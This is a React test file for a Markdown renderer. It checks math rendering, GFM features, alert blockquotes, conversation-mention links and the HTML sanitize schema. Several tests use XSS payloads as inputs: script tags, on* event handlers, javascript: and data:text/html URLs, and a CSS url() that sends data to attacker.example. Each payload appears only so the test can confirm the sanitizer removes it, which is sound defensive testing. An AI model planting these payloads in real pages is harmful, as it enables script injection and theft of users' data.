import React from "react";
import { render, screen } from "@testing-library/react";
import { afterEach, describe, it, expect, vi } from "vitest";
import { sanitize } from "hast-util-sanitize";
import type { Element, Root } from "hast";

import {
  MarkdownRenderer,
  MARKDOWN_SANITIZE_SCHEMA,
} from "#/components/features/markdown/markdown-renderer";

const mentionsFlag = vi.hoisted(() => ({ enabled: true }));

vi.mock("#/hooks/query/use-experimental-features", async (importOriginal) => ({
  ...(await importOriginal<
    typeof import("#/hooks/query/use-experimental-features")
  >()),
  useIsExperimentalFeatureEnabled: (key: string) =>
    key === "conversation_mentions" && mentionsFlag.enabled,
}));

describe("MarkdownRenderer math", () => {
  it("renders inline and block math through KaTeX", () => {
    // Arrange
    const md = [
      "Euler wrote $e^{i\\pi} + 1 = 0$ inline.",
      "",
      "$$",
      "\\int_0^1 x^2 \\, dx = \\frac{1}{3}",
      "$$",
    ].join("\n");

    // Act
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);

    // Assert - KaTeX output, and neither delimiter pair leaks as text.
    expect(container.querySelectorAll(".katex")).toHaveLength(2);
    expect(container.querySelector(".katex-display")).not.toBeNull();
    expect(container.textContent).not.toContain("$$");
    expect(container.textContent).not.toContain("$e^");
  });

  it("leaves invalid LaTeX as readable text instead of throwing", () => {
    // Arrange
    const md = "Broken $\\frac{1$ formula";

    // Act + Assert
    expect(() =>
      render(<MarkdownRenderer>{md}</MarkdownRenderer>),
    ).not.toThrow();
  });

  it.each([false, true])(
    "keeps KaTeX's layout styles on inline math (allowHtml=%s)",
    (allowHtml) => {
      // Inline math is laid out with inline `top`/`height` styles on KaTeX's
      // spans, which the sanitizer refuses. KaTeX therefore runs after the
      // sanitizer; a schema `style` rule would bring back authored
      // `url(…)` / `position: fixed`, which the security tests below forbid.
      const md = "Inline $x^2 + \\frac{1}{3}$ math.";

      // Act
      const { container } = render(
        <MarkdownRenderer allowHtml={allowHtml}>{md}</MarkdownRenderer>,
      );

      // Assert
      expect(
        container.querySelectorAll('.katex [style*="top"]').length,
      ).toBeGreaterThan(0);
      expect(container.textContent).not.toContain("$x^");
    },
  );

  it.each([false, true])(
    "keeps a multi-line block math a centered display block (allowHtml=%s)",
    (allowHtml) => {
      // A fenced `$$` block needs its delimiters on their own lines. Its
      // wrapper class carries `display: block; text-align: center`.
      const md = ["$$", "x^2 + \\frac{1}{3}", "$$"].join("\n");

      // Act
      const { container } = render(
        <MarkdownRenderer allowHtml={allowHtml}>{md}</MarkdownRenderer>,
      );

      // Assert
      expect(container.querySelectorAll(".katex-display")).toHaveLength(1);
      expect(container.textContent).not.toContain("$$");
    },
  );

  it("still sanitizes authored inline HTML around math", () => {
    // Arrange - KaTeX running last must not mean authored HTML escapes it.
    const md = [
      "Math $x^2$ next to HTML.",
      "",
      '<span style="position: fixed; top: 0">overlay</span>',
      "",
      "<script>window.__pwned = 1</script>",
    ].join("\n");

    // Act
    const { container } = render(
      <MarkdownRenderer allowHtml>{md}</MarkdownRenderer>,
    );

    // Assert
    expect(container.querySelector("script")).toBeNull();
    expect(container.querySelector("p > span[style]")).toBeNull();
    expect(container.querySelectorAll(".katex")).toHaveLength(1);
  });

  it("streams a reply with block math to the same text and KaTeX output", () => {
    // Arrange - a `$$` block's blank lines read as paragraph breaks without
    // remark-math, so the block above would freeze before the formula closed.
    const mathReply = [
      "Let us integrate.",
      "",
      "$$",
      "\\int_0^1 x \\, dx = \\frac{1}{2}",
      "$$",
      "",
      "That is the value.",
    ].join("\n");
    const normalize = (text: string | null) =>
      (text ?? "").replace(/\s+/g, " ").trim();

    // Act + Assert - every prefix renders as the finished message would.
    const streamed = render(
      <MarkdownRenderer includeStandard includeHeadings streaming>
        {""}
      </MarkdownRenderer>,
    );

    for (let end = 1; end <= mathReply.length; end += 1) {
      const prefix = mathReply.slice(0, end);
      streamed.rerender(
        <MarkdownRenderer includeStandard includeHeadings streaming>
          {prefix}
        </MarkdownRenderer>,
      );
      const whole = render(
        <MarkdownRenderer includeStandard includeHeadings>
          {prefix}
        </MarkdownRenderer>,
      );
      expect(normalize(streamed.container.textContent)).toBe(
        normalize(whole.container.textContent),
      );
      expect(streamed.container.querySelectorAll(".katex")).toHaveLength(
        whole.container.querySelectorAll(".katex").length,
      );
      whole.unmount();
    }
  });
});

describe("MarkdownRenderer", () => {
  it("renders GFM tables (a GFM-only feature)", () => {
    const md = [
      "| Col A | Col B |",
      "| ----- | ----- |",
      "| 1     | 2     |",
    ].join("\n");

    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);

    const table = container.querySelector("table");
    expect(table).not.toBeNull();
    expect(container.querySelectorAll("th")).toHaveLength(2);
    expect(container.querySelectorAll("td")).toHaveLength(2);
  });

  it("renders GFM strikethrough", () => {
    const { container } = render(
      <MarkdownRenderer>{"~~struck~~ word"}</MarkdownRenderer>,
    );
    expect(container.querySelector("del")).not.toBeNull();
    expect(screen.getByText("struck").tagName.toLowerCase()).toBe("del");
  });

  it("renders GFM task list checkboxes", () => {
    const md = ["- [x] done", "- [ ] todo"].join("\n");
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const checkboxes = container.querySelectorAll('input[type="checkbox"]');
    expect(checkboxes).toHaveLength(2);
    expect((checkboxes[0] as HTMLInputElement).checked).toBe(true);
    expect((checkboxes[1] as HTMLInputElement).checked).toBe(false);
  });

  it("renders inline HTML embedded in markdown", () => {
    const md = "Hello <mark>world</mark> and <kbd>Ctrl+C</kbd>";
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    expect(container.querySelector("mark")?.textContent).toBe("world");
    expect(container.querySelector("kbd")?.textContent).toBe("Ctrl+C");
  });

  it("renders <details>/<summary> for collapsible sections", () => {
    const md = [
      "<details>",
      "<summary>Show more</summary>",
      "",
      "Hidden content",
      "</details>",
    ].join("\n");
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    expect(container.querySelector("details")).not.toBeNull();
    expect(container.querySelector("summary")?.textContent).toBe("Show more");
  });

  it("strips <script> tags via rehype-sanitize", () => {
    const md = "Hello<script>window.__pwn = true;</script> world";
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    expect(container.querySelector("script")).toBeNull();
    // The text content surrounding the script must still be there.
    expect(container.textContent).toContain("Hello");
    expect(container.textContent).toContain("world");
  });

  it("strips inline event handlers (onclick, etc.) via rehype-sanitize", () => {
    const md = '<button onclick="window.__pwn=true">Click me</button>';
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const button = container.querySelector("button");
    // The element itself may pass through (it's a normal HTML button) but
    // the onclick attribute must be gone.
    if (button) {
      expect(button.getAttribute("onclick")).toBeNull();
    }
  });

  it("strips javascript: URLs in anchor hrefs", () => {
    // Use raw HTML so we test the sanitizer end-to-end (markdown's own
    // link syntax escapes this differently).
    const md = '<a href="javascript:alert(1)">click</a>';
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const anchor = container.querySelector("a");
    // Two acceptable sanitize outcomes:
    //   (1) the anchor is stripped entirely → `anchor === null`,
    //   (2) the anchor survives but its dangerous href was dropped.
    // What's NOT acceptable is keeping the javascript: URL. Assert
    // explicitly in both branches so we never accidentally pass on a
    // sanitizer that smuggles the link through unmodified by removing
    // the surrounding wrapper (in which case the `if (anchor)` check
    // would short-circuit silently).
    if (anchor === null) {
      // Sanitizer dropped the anchor entirely — verifiably safe.
      expect(anchor).toBeNull();
    } else {
      expect(anchor.getAttribute("href") ?? "").not.toMatch(/^javascript:/i);
    }
  });

  it("does not honor `style` attributes (CSS-injection class of attacks)", () => {
    // CSS can be a side channel for data exfiltration
    // (`background-image: url("https://attacker.example/?cookie=…")`) or
    // for clickjacking/UI redress (`position: fixed; top: 0; …`). Our
    // schema deliberately omits `style` from the allowed attribute list
    // so the sanitizer drops it.
    const md =
      "<div style=\"background:url('https://attacker.example/exfil')\">x</div>";
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const div = container.querySelector("div");
    expect(div).not.toBeNull();
    // The style attribute must be gone (or at minimum not contain the
    // attacker URL).
    expect(div?.getAttribute("style") ?? "").not.toMatch(/attacker\.example/i);
    expect(div?.getAttribute("style")).toBeNull();
  });

  it("blocks data:text/html URLs in img src", () => {
    // `data:` covers arbitrary mime types, not just images — allowing
    // it on `<img src>` would let an authored doc round-trip an HTML
    // document with no schema validation. Our protocol allow-list for
    // src is restricted to http(s).
    const md = '<img src="data:text/html,<script>alert(1)</script>" alt="x">';
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const img = container.querySelector("img");
    // The sanitizer may either drop src entirely or drop the whole tag —
    // either way the data:text/html URL must not survive.
    expect(img?.getAttribute("src") ?? "").not.toMatch(/^data:/i);
  });

  it("strips other inline event handlers (onerror, onload, onmouseover)", () => {
    const cases = [
      '<img src="https://example.com/x.png" onerror="window.__pwn=1">',
      '<div onmouseover="window.__pwn=1">hover</div>',
      '<a href="https://example.com" onfocus="window.__pwn=1">link</a>',
    ];
    for (const md of cases) {
      const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      // Whichever tag survived must not carry an on* handler attribute.
      const element = container.querySelector("img, div, a");
      if (element) {
        for (const attr of element.getAttributeNames()) {
          expect(attr.toLowerCase()).not.toMatch(/^on/);
        }
      }
    }
  });

  it("keeps http(s) and mailto: URLs intact", () => {
    const md =
      "[external](https://example.com) and [mail](mailto:a@example.com)";
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    const anchors = container.querySelectorAll("a");
    const hrefs = Array.from(anchors).map((a) => a.getAttribute("href"));
    expect(hrefs).toContain("https://example.com");
    expect(hrefs).toContain("mailto:a@example.com");
  });

  it("drops <iframe> tags (not in the allow-list)", () => {
    const md = '<iframe src="https://evil.example.com"></iframe>';
    const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
    expect(container.querySelector("iframe")).toBeNull();
  });

  it("strips raw HTML when allowHtml=false", () => {
    const md = "Hello <mark>world</mark>";
    const { container } = render(
      <MarkdownRenderer allowHtml={false}>{md}</MarkdownRenderer>,
    );
    // <mark> should not be parsed; the text should still appear.
    expect(container.querySelector("mark")).toBeNull();
    expect(container.textContent).toContain("world");
  });

  describe("GitHub-style alert blockquotes", () => {
    const ALERT_CASES: Array<{ marker: string; label: string }> = [
      { marker: "NOTE", label: "Note" },
      { marker: "TIP", label: "Tip" },
      { marker: "IMPORTANT", label: "Important" },
      { marker: "WARNING", label: "Warning" },
      { marker: "CAUTION", label: "Caution" },
    ];

    it.each(ALERT_CASES)(
      "renders the $marker alert with title and body",
      ({ marker, label }) => {
        const md = [`> [!${marker}]`, "> Body content for the alert."].join(
          "\n",
        );
        const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);

        const alert = screen.getByTestId(
          `markdown-alert-${marker.toLowerCase()}`,
        );
        expect(alert).not.toBeNull();
        // Title label must appear and the original `[!TYPE]` marker must not.
        expect(alert.textContent).toContain(label);
        expect(alert.textContent).toContain("Body content for the alert.");
        expect(alert.textContent).not.toContain(`[!${marker}]`);
        // The styled alert is rendered as a <div>, not a <blockquote>.
        expect(container.querySelector("blockquote")).toBeNull();
      },
    );

    it("accepts the marker with lowercase casing", () => {
      const md = ["> [!warning]", "> mixed-case body"].join("\n");
      render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      const alert = screen.getByTestId("markdown-alert-warning");
      expect(alert.textContent).toContain("Warning");
      expect(alert.textContent).toContain("mixed-case body");
    });

    it("renders the linked-issue example end-to-end", () => {
      // The exact snippet from the bug report.
      const md = [
        "> [!WARNING]",
        "> This project is in sandbox phase. It may be vibecoded, untested, or out of date. OpenHands takes no responsibility for the code or its support. [Learn more](https://github.com/OpenHands/incubator-program).",
      ].join("\n");

      render(<MarkdownRenderer includeStandard>{md}</MarkdownRenderer>);

      const alert = screen.getByTestId("markdown-alert-warning");
      expect(alert.textContent).toContain("Warning");
      expect(alert.textContent).toContain("This project is in sandbox phase.");
      expect(alert.textContent).not.toContain("[!WARNING]");
      // The inline link inside the alert body still renders as an anchor.
      const link = alert.querySelector("a");
      expect(link?.getAttribute("href")).toBe(
        "https://github.com/OpenHands/incubator-program",
      );
    });

    it("leaves regular blockquotes (no [!TYPE] marker) as <blockquote>", () => {
      const md = ["> Just a normal quote.", "> Second line."].join("\n");
      const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      expect(container.querySelector("blockquote")).not.toBeNull();
      expect(screen.queryByTestId(/^markdown-alert-/)).toBeNull();
    });

    it("does not treat unknown alert types as alerts", () => {
      const md = ["> [!UNKNOWN]", "> body"].join("\n");
      const { container } = render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      expect(screen.queryByTestId(/^markdown-alert-/)).toBeNull();
      // Falls back to a regular blockquote that still contains the literal
      // marker text so the user can see what they wrote.
      const bq = container.querySelector("blockquote");
      expect(bq).not.toBeNull();
      expect(bq?.textContent).toContain("[!UNKNOWN]");
    });

    it("survives rehype-sanitize (className passes through unchanged)", () => {
      // Regression guard: if a future schema change strips className from
      // the blockquote, the renderer would fall back to a plain blockquote
      // and the test-id would disappear.
      const md = ["> [!WARNING]", "> sanitized body"].join("\n");
      render(<MarkdownRenderer>{md}</MarkdownRenderer>);
      expect(screen.getByTestId("markdown-alert-warning")).not.toBeNull();
    });
  });
});

// Direct tests against MARKDOWN_SANITIZE_SCHEMA. End-to-end
// MarkdownRenderer tests can't reach these because our custom `anchor`
// component always hard-codes target/rel — so even a buggy schema (one
// that strips `rel` from HAST) would still produce a safe-looking final
// `<a>`. We run `hast-util-sanitize` directly on hand-built HAST trees
// to assert what the schema does and doesn't pass through.
describe("MARKDOWN_SANITIZE_SCHEMA", () => {
  function makeAnchor(properties: Record<string, unknown>): Root {
    return {
      type: "root",
      children: [
        {
          type: "element",
          tagName: "a",
          properties,
          children: [{ type: "text", value: "link" }],
        } as Element,
      ],
    };
  }

  function firstAnchor(tree: Root): Element | null {
    const node = tree.children[0];
    return node && node.type === "element" ? (node as Element) : null;
  }

  it("preserves space-separated rel values on raw HTML anchors (regression for fc208bc)", () => {
    // The old schema used `["rel", "noopener", "noreferrer", "nofollow"]`,
    // which is rehype-sanitize's "exact match against allowed values"
    // form — it would reject `rel="noopener noreferrer"` (the canonical
    // safe-link incantation) because the *combined* string isn't in the
    // allowed-values list. With the fix this test must pass: rel is
    // preserved verbatim.
    const tree = sanitize(
      makeAnchor({
        href: "https://example.com",
        target: "_blank",
        rel: "noopener noreferrer",
      }),
      MARKDOWN_SANITIZE_SCHEMA,
    ) as Root;

    const a = firstAnchor(tree);
    expect(a).not.toBeNull();
    // hast-util-sanitize stores `rel` as an array of tokens; reassemble.
    const relProp = a?.properties?.rel;
    const rel = Array.isArray(relProp) ? relProp.join(" ") : relProp;
    expect(rel).toBe("noopener noreferrer");
    expect(a?.properties?.target).toBe("_blank");
    expect(a?.properties?.href).toBe("https://example.com");
  });

  it("preserves rel even when it carries unusual but-safe tokens like `nofollow ugc`", () => {
    // Every `rel` keyword except `opener` passes through untouched.
    const tree = sanitize(
      makeAnchor({
        href: "https://example.com",
        rel: "nofollow ugc",
      }),
      MARKDOWN_SANITIZE_SCHEMA,
    ) as Root;

    const a = firstAnchor(tree);
    const relProp = a?.properties?.rel;
    const rel = Array.isArray(relProp) ? relProp.join(" ") : relProp;
    expect(rel).toBe("nofollow ugc");
  });

  it("drops a bare rel=opener", () => {
    const tree = sanitize(
      makeAnchor({
        href: "https://example.com",
        target: "_blank",
        rel: "opener",
      }),
      MARKDOWN_SANITIZE_SCHEMA,
    ) as Root;

    const relProp = firstAnchor(tree)?.properties?.rel;
    const rel = Array.isArray(relProp) ? relProp.join(" ") : relProp;
    expect(rel ?? "").toBe("");
  });

  it("drops opener but keeps the other tokens when rel carries several", () => {
    const tree = sanitize(
      makeAnchor({
        href: "https://example.com",
        target: "_blank",
        rel: ["noreferrer", "opener"],
      }),
      MARKDOWN_SANITIZE_SCHEMA,
    ) as Root;

    const relProp = firstAnchor(tree)?.properties?.rel;
    const rel = Array.isArray(relProp) ? relProp.join(" ") : relProp;
    expect(rel).toBe("noreferrer");
  });

  it("drops the whole rel when opener rides along in the string shape", () => {
    // sanitize can't split a string `rel`, so the whole value goes.
    const tree = sanitize(
      makeAnchor({
        href: "https://example.com",
        target: "_blank",
        rel: "noreferrer opener",
      }),
      MARKDOWN_SANITIZE_SCHEMA,
    ) as Root;

    const relProp = firstAnchor(tree)?.properties?.rel;
    const rel = Array.isArray(relProp) ? relProp.join(" ") : relProp;
    expect(rel ?? "").toBe("");
  });

  it("drops the string shape whichever end opener sits at, in any case", () => {
    for (const value of ["opener noreferrer", "NOREFERRER OPENER", "OPENER"]) {
      const tree = sanitize(
        makeAnchor({ href: "https://example.com", rel: value }),
        MARKDOWN_SANITIZE_SCHEMA,
      ) as Root;

      const relProp = firstAnchor(tree)?.properties?.rel;
      const rel = Array.isArray(relProp) ? relProp.join(" ") : relProp;
      expect(rel ?? "").toBe("");
    }
  });

  it("keeps noopener, which merely contains the letters of opener", () => {
    for (const value of ["noopener", "noopener noreferrer", "NOOPENER"]) {
      const tree = sanitize(
        makeAnchor({ href: "https://example.com", rel: value }),
        MARKDOWN_SANITIZE_SCHEMA,
      ) as Root;

      const relProp = firstAnchor(tree)?.properties?.rel;
      const rel = Array.isArray(relProp) ? relProp.join(" ") : relProp;
      expect(rel).toBe(value);
    }
  });

  it("matches rel=opener case-insensitively", () => {
    const tree = sanitize(
      makeAnchor({ href: "https://example.com", rel: "OPENER" }),
      MARKDOWN_SANITIZE_SCHEMA,
    ) as Root;

    const relProp = firstAnchor(tree)?.properties?.rel;
    const rel = Array.isArray(relProp) ? relProp.join(" ") : relProp;
    expect(rel ?? "").toBe("");
  });

  it.each(["frame-name", "_top", "_parent"])("drops target=%s", (target) => {
    const tree = sanitize(
      makeAnchor({ href: "https://example.com", target }),
      MARKDOWN_SANITIZE_SCHEMA,
    ) as Root;

    expect(firstAnchor(tree)?.properties?.target).toBeUndefined();
  });

  it.each(["_blank", "_self"])("keeps target=%s", (target) => {
    const tree = sanitize(
      makeAnchor({ href: "https://example.com", target }),
      MARKDOWN_SANITIZE_SCHEMA,
    ) as Root;

    expect(firstAnchor(tree)?.properties?.target).toBe(target);
  });
});

// Without `includeStandard` the `anchor` component isn't used, so the
// schema alone decides what reaches the DOM.
describe("MarkdownRenderer without includeStandard", () => {
  it("does not let rel=opener reach the DOM", () => {
    const { container } = render(
      <MarkdownRenderer>
        {`<a href="https://evil.example" target="_blank" rel="opener">x</a>`}
      </MarkdownRenderer>,
    );

    const anchorEl = container.querySelector("a");
    expect(anchorEl).not.toBeNull();
    expect(anchorEl?.getAttribute("rel") ?? "").not.toContain("opener");
  });

  it("does not let an arbitrary target reach the DOM", () => {
    const { container } = render(
      <MarkdownRenderer>
        {`<a href="https://evil.example" target="frame-name">x</a>`}
      </MarkdownRenderer>,
    );

    expect(container.querySelector("a")?.getAttribute("target")).toBeNull();
  });

  it("still renders an ordinary external link", () => {
    const { container } = render(
      <MarkdownRenderer>
        {`<a href="https://example.com" target="_blank" rel="noopener noreferrer">x</a>`}
      </MarkdownRenderer>,
    );

    const anchorEl = container.querySelector("a");
    expect(anchorEl?.getAttribute("href")).toBe("https://example.com");
    expect(anchorEl?.getAttribute("target")).toBe("_blank");
    expect(anchorEl?.getAttribute("rel")).toBe("noopener noreferrer");
  });
});

describe("MarkdownRenderer conversation mentions", () => {
  const hex = "4f2c9e0a1b2c4d5e8f90a1b2c3d4e5f6";
  // Conversation routes use the dashed id, as the sidebar links do.
  const dashed = "4f2c9e0a-1b2c-4d5e-8f90-a1b2c3d4e5f6";

  afterEach(() => {
    mentionsFlag.enabled = true;
  });

  it("shows a mention as plain text while conversation mentions are off", () => {
    mentionsFlag.enabled = false;
    render(
      <MarkdownRenderer>
        {`Ask [Fix export](conversation:${hex}) first.`}
      </MarkdownRenderer>,
    );
    expect(screen.queryByTestId("conversation-mention")).toBeNull();
    expect(screen.getByTestId("conversation-mention-text").textContent).toBe(
      "Fix export",
    );
  });

  it.each([true, false])(
    "opens [Title](conversation:<id>) in place (includeStandard %s)",
    (includeStandard) => {
      render(
        <MarkdownRenderer includeStandard={includeStandard}>
          {`Ask [Fix export](conversation:${hex}) first.`}
        </MarkdownRenderer>,
      );
      const link = screen.getByTestId("conversation-mention");
      expect(link.textContent).toBe("Fix export");
      expect(link.getAttribute("href")).toMatch(
        new RegExp(`/conversations/${dashed}$`),
      );
      expect(link.getAttribute("target")).toBeNull();
    },
  );

  it("keeps mentions working with a custom link renderer", () => {
    function CustomLink({ href, children }: React.ComponentProps<"a">) {
      return (
        <a href={href} data-testid="custom-link">
          {children}
        </a>
      );
    }
    render(
      <MarkdownRenderer
        components={{ a: CustomLink }}
        content={`[A](conversation:${hex}) [docs](https://example.com)`}
      />,
    );
    expect(screen.getByTestId("conversation-mention").textContent).toBe("A");
    expect(screen.getByTestId("custom-link").textContent).toBe("docs");
  });

  it("accepts a dashed id and keeps other links external", () => {
    render(
      <MarkdownRenderer
        includeStandard
        content="[A](conversation:4f2c9e0a-1b2c-4d5e-8f90-a1b2c3d4e5f6) and [docs](https://example.com)"
      />,
    );
    expect(
      screen.getByTestId("conversation-mention").getAttribute("href"),
    ).toMatch(new RegExp(`/conversations/${dashed}$`));
    const docs = screen.getByText("docs");
    expect(docs.getAttribute("target")).toBe("_blank");
  });

  it("shows a malformed mention as its text, and keeps other schemes out", () => {
    const { container } = render(
      <MarkdownRenderer
        includeStandard
        content="[old notes](conversation:not-an-id) [y](javascript:alert(1))"
      />,
    );
    expect(screen.queryByTestId("conversation-mention")).toBeNull();
    expect(screen.getByText("old notes").closest("a")).toBeNull();
    for (const a of container.querySelectorAll("a")) {
      expect(a.getAttribute("href") ?? "").not.toMatch(
        /^(javascript|conversation):/,
      );
    }
  });
});
